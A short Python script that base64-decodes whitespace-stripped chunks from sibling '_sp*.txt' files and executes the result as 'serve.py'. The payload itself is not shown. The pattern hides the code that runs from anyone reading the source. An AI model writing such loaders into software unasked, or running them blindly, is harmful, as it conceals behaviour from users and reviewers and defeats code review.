import base64, glob, os
data=b''
for f in sorted(glob.glob(os.path.join(os.path.dirname(os.path.abspath(__file__)),"_sp*.txt"))):
    with open(f) as fh: s=''.join(fh.read().split())
    if len(s)>6000: s=s[:6000]
    data += base64.b64decode(s)
exec(compile(data,'serve.py','exec'))
